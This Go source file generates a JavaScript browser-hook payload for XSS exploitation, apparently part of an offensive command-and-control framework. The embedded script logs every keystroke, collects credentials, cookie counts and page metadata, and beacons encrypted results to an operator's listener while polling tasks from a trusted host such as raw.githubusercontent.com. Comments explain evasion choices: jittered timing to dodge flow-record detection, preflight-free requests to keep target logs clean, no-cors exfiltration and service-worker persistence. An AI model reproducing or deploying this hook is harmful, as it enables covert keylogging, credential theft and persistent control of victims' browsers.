package browserhook

import (
	"fmt"
	"strings"
)

// Transport selects how the hook talks to the operator.
type Transport string

const (
	// TransportXHR: one periodic POST carries results up and tasks down, to the
	// operator's own listener. Simplest, acknowledged, lowest latency.
	TransportXHR Transport = "xhr"

	// TransportLoTS: the asymmetric split. Tasking is POLLED from a trusted host
	// that sends Access-Control-Allow-Origin (verified: raw.githubusercontent.com
	// does); results are pushed with `mode: 'no-cors'`, which needs no CORS at all.
	//
	// WHY SPLIT IT. A page's JavaScript may SEND cross-origin freely but may only
	// READ a response the server opted into with a CORS header. Mainstream SaaS
	// APIs do not send one for authenticated calls, and putting a bearer token in
	// the page to use them would burn the token — so "LoTS from the browser" is
	// not symmetrical. Reading is therefore restricted to hosts that do send the
	// header, and writing uses the no-CORS path.
	//
	// HONEST COST: a no-cors response is opaque, so the hook cannot tell whether a
	// result arrived. It retries by sequence number, which means the operator can
	// receive duplicates. Tasking latency is the trusted host's cache TTL, not the
	// poll interval.
	TransportLoTS Transport = "lots"
)

// Options configures a generated hook.
type Options struct {
	Transport Transport

	// BeaconURL is where the hook POSTs (xhr), or where results go with no-cors
	// (lots). Absolute, because the hook may be served from a different host than
	// it talks to.
	BeaconURL string

	// HookURL is the payload's OWN url. The hook needs it for exactly one thing: the
	// service-worker generator, whose whole job is to re-inject this script tag into
	// future navigations. Everything else uses BeaconURL.
	HookURL string

	// TaskURL is the CORS-enabled trusted URL polled for tasking. lots mode only.
	TaskURL string

	// KeyHex is the baked channel key (Sealer.KeyHex).
	KeyHex string

	// IntervalMS is the base beacon period; JitterPct spreads it so the interval
	// is not itself a fingerprint. A fixed period is the single easiest thing to
	// spot in a flow record.
	IntervalMS int
	JitterPct  int

	// AutoCapture fires `capture` on the first beacon without being asked. On by
	// default: a blind XSS exists to answer "where did my payload fire", and waiting for
	// an operator to notice the new session loses that answer if the tab closes first.
	// Off is a deliberate choice for a quieter hook — one fewer result in the first
	// seconds, at the cost of the question going unanswered.
	AutoCapture bool
	// NoAutoCapture is how a caller turns it OFF. A plain bool defaulting to false
	// cannot express "on unless asked otherwise", and silently inverting the field name
	// in the constructor would be worse than an explicit opt-out.
	NoAutoCapture bool

	// MarkerOpen/MarkerClose bracket the sealed task blob on the trusted host, so
	// it can sit among ordinary file content. PSK-derived (keyderiv.Marker) — the
	// same convention pkg/lots and the LoTS dead-drop use.
	MarkerOpen, MarkerClose string
}

func boolJS(b bool) string {
	if b {
		return "true"
	}
	return "false"
}

func (o Options) withDefaults() Options {
	if o.Transport == "" {
		o.Transport = TransportXHR
	}
	if o.IntervalMS <= 0 {
		o.IntervalMS = 5000
	}
	if o.JitterPct < 0 || o.JitterPct > 90 {
		o.JitterPct = 30
	}
	return o
}

// Validate refuses a configuration that cannot work, instead of emitting a hook
// that silently does nothing in the victim's page — where nobody can debug it.
func (o Options) Validate() error {
	o = o.withDefaults()
	if o.KeyHex == "" {
		return ErrNoPSK
	}
	if o.BeaconURL == "" {
		return fmt.Errorf("browserhook: no beacon URL")
	}
	switch o.Transport {
	case TransportXHR:
	case TransportLoTS:
		if o.TaskURL == "" {
			return fmt.Errorf("browserhook: lots transport needs a task URL (a CORS-enabled trusted host)")
		}
		if o.MarkerOpen == "" || o.MarkerClose == "" {
			return fmt.Errorf("browserhook: lots transport needs PSK-derived markers")
		}
	default:
		return fmt.Errorf("browserhook: unknown transport %q", o.Transport)
	}
	return nil
}

// HookJS renders the payload. It is deliberately one small IIFE with no
// dependencies: nothing is fetched from a CDN, so the hook adds no third-party
// request to the victim's page and works under a CSP that allows its own origin.
func HookJS(o Options) (string, error) {
	o = o.withDefaults()
	if err := o.Validate(); err != nil {
		return "", err
	}

	// Identifier names are short and generic. They are NOT randomised per build:
	// the payload is minified-looking either way, and a per-build rename would
	// give a false sense of evading a signature that matches on structure (the
	// shape of the crypto + beacon loop), which is what our own YARA rules do.
	js := `(()=>{if(window.__rdh)return;window.__rdh=1;
{{chacha}}
const KEY="{{key}}",BEACON="{{beacon}}",HOOK="{{hookurl}}",IVAL={{interval}},JIT={{jitter}};
const TRANSPORT="{{transport}}",TASKURL="{{taskurl}}",MO="{{mopen}}",MC="{{mclose}}";
const AUTOCAP={{autocap}};
const SID=[...crypto.getRandomValues(new Uint8Array(8))].map(b=>b.toString(16).padStart(2,"0")).join("");
let SEQ=0,KEYS=[],CREDS=[],ck=null,seen=new Set();
// OVCLOSE removes a mounted overlay. Idempotent, and returns whether one was there —
// deploying a second overlay over the first would stack two modal backdrops.
function OVCLOSE(){const h=document.getElementById("__rdov");if(h){h.remove();return true;}return false;}

// ── sealing ──
// AES-256-GCM through WebCrypto where the page is a SECURE CONTEXT, and
// ChaCha20-Poly1305 from this payload where it is not. crypto.subtle exists only on
// HTTPS/localhost (MDN), and a great many internal applications are plain http:// —
// without the fallback the hook threw on its first seal, the loop swallowed it, and
// it made ZERO requests forever. The suite travels as the first envelope byte so the
// listener answers in the suite this browser can open.
const bytes=h=>{const a=new Uint8Array(h.length/2);for(let i=0;i<a.length;i++)a[i]=parseInt(h.substr(i*2,2),16);return a;};
const SUBTLE=!!(globalThis.crypto&&globalThis.crypto.subtle);
const SUITE=SUBTLE?1:2;
const RAWKEY=bytes(KEY);
async function key(){if(!ck)ck=await crypto.subtle.importKey("raw",RAWKEY,"AES-GCM",false,["encrypt","decrypt"]);return ck;}
const b64=u=>btoa(String.fromCharCode(...u));
const unb64=s=>{const d=atob(s),u=new Uint8Array(d.length);for(let i=0;i<d.length;i++)u[i]=d.charCodeAt(i);return u;};
async function seal(obj){
 const iv=crypto.getRandomValues(new Uint8Array(12));
 const pt=new TextEncoder().encode(JSON.stringify(obj));
 const ct=SUBTLE
  ?new Uint8Array(await crypto.subtle.encrypt({name:"AES-GCM",iv},await key(),pt))
  :ccpSeal(RAWKEY,iv,pt);
 const out=new Uint8Array(1+iv.length+ct.length);
 out[0]=SUITE;out.set(iv,1);out.set(ct,1+iv.length);
 return b64(out);}
async function open(tok){
 const raw=unb64(tok),su=raw[0],iv=raw.slice(1,13),body=raw.slice(13);
 if(su===1&&!SUBTLE)throw new Error("reply sealed with AES-GCM but this page is not a secure context");
 const pt=su===1
  ?new Uint8Array(await crypto.subtle.decrypt({name:"AES-GCM",iv},await key(),body))
  :ccpOpen(RAWKEY,iv,body);
 return JSON.parse(new TextDecoder().decode(pt));}

// ── modules. Each returns data or throws; a throw is reported as the finding, ──
// ── because "CSP blocked this" is worth more to the operator than silence.    ──
const MODULES={
{{modules}}
};

async function run(t){try{return{id:t.id,m:t.m,d:await MODULES[t.m](t.a,t.p)};}
 catch(e){return{id:t.id,m:t.m,e:String(e&&e.message||e)};}}

// ── transport ────────────────────────────────────────────────────────────────
function meta(){
 let scr="";try{scr=screen.width+"x"+screen.height;}catch(e){}
 let ck=0;try{ck=document.cookie?document.cookie.split("; ").filter(Boolean).length:0;}catch(e){}
 return{id:SID,origin:location.origin,url:location.href,
  referrer:document.referrer||"",ua:navigator.userAgent,
  title:(document.title||"").slice(0,200),
  lang:navigator.language||"",
  platform:(navigator.platform||""),
  screen:scr,cookies:ck};}

async function post(body,noCors){
 // text/plain keeps this a CORS-"simple" request: no preflight, so no OPTIONS
 // appears in the target's logs and no CORS header is required outbound.
 const init={method:"POST",body,headers:{"Content-Type":"text/plain;charset=UTF-8"},
  credentials:"omit",cache:"no-store",keepalive:true};
 if(noCors)init.mode="no-cors";
 return fetch(BEACON,init);
}

async function beatXHR(results){
 const r=await post(await seal({...meta(),seq:++SEQ,r:results}),false);
 if(!r.ok)return[];
 const txt=(await r.text()).trim();
 if(!txt)return[];
 try{const m=await open(txt);return m.t||[];}catch(e){return[];}
}

async function beatLoTS(results){
 // The envelope goes out on EVERY beat, not only when there is loot. Sending only
 // on results would make a hooked browser invisible until it was tasked — and it
 // cannot be tasked before the operator has seen its session id. The asymmetry of
 // this transport is about READING a response, not about writing.
 await post(await seal({...meta(),seq:++SEQ,r:results}),true).catch(()=>{});
 // Tasking is READ from the trusted host, which must send CORS. Cache-bust so a
 // CDN does not serve a stale task list.
 try{
  const r=await fetch(TASKURL+(TASKURL.includes("?")?"&":"?")+"_="+Date.now(),
   {cache:"no-store",credentials:"omit"});
  if(!r.ok)return[];
  const body=await r.text();
  const i=body.indexOf(MO),j=body.indexOf(MC);
  if(i<0||j<=i)return[];
  const m=await open(body.slice(i+MO.length,j).trim());
  // The trusted host holds one blob the operator rewrites, so the same tasks are
  // seen until it changes: de-duplicate by task id.
  return (m.t||[]).filter(t=>!seen.has(t.id)&&(seen.add(t.id),true));
 }catch(e){return[];}
}

const beat=TRANSPORT==="lots"?beatLoTS:beatXHR;

// ── loop. Jittered, because a fixed period is the easiest thing to spot in a  ──
// ── flow record. Errors never break the loop: a hook that stops on one failed ──
// ── request is a hook that dies on a captive portal.                          ──
let queue=[],first=true;
async function tick(){
 try{
  // Auto-capture on the FIRST beat, because a blind XSS answers "where did my payload
  // fire" and waiting for the operator to notice and task it loses that answer if the
  // tab closes first. AUTOCAP is a build option, not a hardcoded behaviour.
  if(first&&AUTOCAP){first=false;queue.push(await run({id:"auto-1",m:"capture"}));}
  else if(first){first=false;}
  if(KEYS.length){queue.push({id:"k-"+(++SEQ),m:"keys",d:KEYS.splice(0)});}
  // Credentials are their own result kind so the console can separate them from loot
  // without parsing an overlay's field names.
  if(CREDS.length){queue.push({id:"c-"+(++SEQ),m:"creds",d:CREDS.splice(0)});}
  const tasks=await beat(queue.splice(0));
  for(const t of tasks){if(MODULES[t.m])queue.push(await run(t));
   else queue.push({id:t.id,m:t.m,e:"unknown module"});}
 }catch(e){}
 const j=IVAL*(JIT/100);
 setTimeout(tick,IVAL-j+Math.random()*2*j);
}

addEventListener("keydown",e=>{if(KEYS.length<4000)KEYS.push({k:e.key,t:Date.now(),
 f:(e.target&&(e.target.name||e.target.id||e.target.type))||""});},true);
tick();})();`

	rep := strings.NewReplacer(
		"{{key}}", o.KeyHex,
		"{{beacon}}", o.BeaconURL,
		"{{hookurl}}", o.HookURL,
		"{{interval}}", fmt.Sprint(o.IntervalMS),
		"{{jitter}}", fmt.Sprint(o.JitterPct),
		"{{transport}}", string(o.Transport),
		"{{taskurl}}", o.TaskURL,
		"{{mopen}}", o.MarkerOpen,
		"{{mclose}}", o.MarkerClose,
		"{{modules}}", moduleJS(),
		"{{chacha}}", chachaJS,
		"{{autocap}}", boolJS(o.AutoCapture),
	)
	return rep.Replace(js), nil
}
